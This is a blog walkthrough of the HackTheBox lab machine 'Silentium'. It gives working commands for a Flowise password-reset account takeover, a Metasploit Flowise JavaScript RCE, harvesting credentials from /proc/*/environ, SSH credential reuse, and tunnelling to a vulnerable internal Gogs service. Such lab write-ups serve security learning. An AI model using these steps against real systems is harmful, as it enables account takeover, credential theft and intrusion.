---
title: "Hackthebox Silentium Walkthrough"
description: "Hackthebox Silentium Walkthrough"
date: 2026-12-29 00:00:00 +0530
categories: [Walkthrough]
tags: [hackthebox,Silentium,Walkthrough,Linux]
image :
    path : /assets/img/silentium/banner.png
---

- Silentium is a Linux Medium Level Machine . a staging subdomain runs Flowise , where an account takeover in the forgot password flow lets me reset the admin password , and an authenticated JavaScript RCE drops me as root inside a docker container . the container environment leaks the ben SSH password , which gets me the user flag on the host . finally an internal Gogs instance running as root is vulnerable to a known RCE , which i reach through an SSH tunnel to land as root .

## <span style="color: DarkSalmon;"><b># Enumeration</b></span>
-----

The nmap scan shows SSH and an nginx server redirecting to silentium.htb .

```
nmap -sC -sV -p- 10.129.17.181 --min-rate=5000
```

```
22/tcp open  ssh     OpenSSH 9.6p1 Ubuntu
80/tcp open  http    nginx 1.24.0 (Ubuntu)
|_http-title: Did not follow redirect to http://silentium.htb/
```

Virtual host fuzzing finds a staging subdomain .

```
ffuf -u "http://silentium.htb" -H "Host: FUZZ.silentium.htb" -w /usr/share/seclists/Discovery/DNS/subdomains-top1million-5000.txt -fs 178
```

```
staging                 [Status: 200, Size: 3142]
```

The staging site is a Flowise instance , an AI agent builder .

```
whatweb http://staging.silentium.htb/signin
```

```
Meta-Author[FlowiseAI], Title[Flowise - Build AI Agents, Visually]
```

## <span style="color: DarkSalmon;"><b># Foothold</b></span>
-----

Flowise is vulnerable to an account takeover in its password reset flow . calling the forgot-password endpoint returns the admin user object including a usable tempToken , which i then feed into reset-password to set a new password of my choosing for ben .

```
curl -X POST http://staging.silentium.htb/api/v1/account/forgot-password -H "Content-Type: application/json" -d '{"user": {"email": "ben@silentium.htb"}}'
```

```
"tempToken":"wMZ9zob4bDClQ062rezZ5jJAk3hkpWLN2ko1h8yE6YPjosWAgO0kwjahn2jVqax2"
```

```
curl -X POST http://staging.silentium.htb/api/v1/account/reset-password -H "Content-Type: application/json" -d '{"user": {"email": "ben@silentium.htb","tempToken": "wMZ9zob4bDClQ062rezZ5jJAk3hkpWLN2ko1h8yE6YPjosWAgO0kwjahn2jVqax2","password": "Nothing@1234"}}'
```

![](/assets/img/silentium/20260412061335.png)

With admin access to Flowise i use the authenticated JavaScript RCE . i used the metasploit module which handles the login and payload for me .

```
msf exploit(multi/http/flowise_js_rce) > set FLOWISE_EMAIL ben@silentium.htb
msf exploit(multi/http/flowise_js_rce) > set FLOWISE_PASSWORD Nothing@1234
msf exploit(multi/http/flowise_js_rce) > set vhost staging.silentium.htb
msf exploit(multi/http/flowise_js_rce) > exploit
```

```
[+] The target appears to be vulnerable. (affected: >= 2.2.7-patch.1 and < 3.0.6)
meterpreter >
```

This gives me root , but only inside a docker container . reading the process environment leaks a set of passwords , including one for SMTP that matches ben .

```
cat /proc/*/environ
```

```
FLOWISE_USERNAME=ben
SMTP_PASSWORD=r04D!!_R4ge
```

Those creds work for ben over SSH on the real host , giving me the user flag .

```
ssh ben@10.129.17.183
ben@silentium:~$ cat user.txt
```

## <span style="color: DarkSalmon;"><b># Privilege Escalation</b></span>
-----

On the host , local enumeration shows a gogs service running as root and an internal port `127.0.0.1:3001` that is only reachable locally . i forward it over SSH and confirm it is a Gogs instance .

```
ssh -L 3001:127.0.0.1:3001 ben@silentium.htb
whatweb http://127.0.0.1:3001/
```

```
Meta-Author[Gogs], Title[Gogs]
```

This Gogs version is vulnerable to CVE-2025-8110 , a remote code execution bug . since the gogs service runs as root , exploiting it gives me a shell as root and the final flag .

```
root@silentium:/opt/gogs/gogs/data/tmp/local-repo/2# cat /root/root.txt
```

![](/assets/img/silentium/20260412073250.png)

## <span style="color: DarkSalmon;"><b># Final Thoughts</b></span>
--------

I hope this blog continues to be helpful in your learning journey!. If you find this blog helpful, I’d love to hear your thoughts ; my inbox is always open for feedback. Please excuse any typos, and feel free to point them out so I can correct them. Thanks for understanding and happy learning!. You can contact me on Linkedin and Twitter <br>
[linkdin](https://www.linkedin.com/in/hitesh-sharma-413862245/) <br>
[Twitter](https://x.com/Archtrmntor)<br>
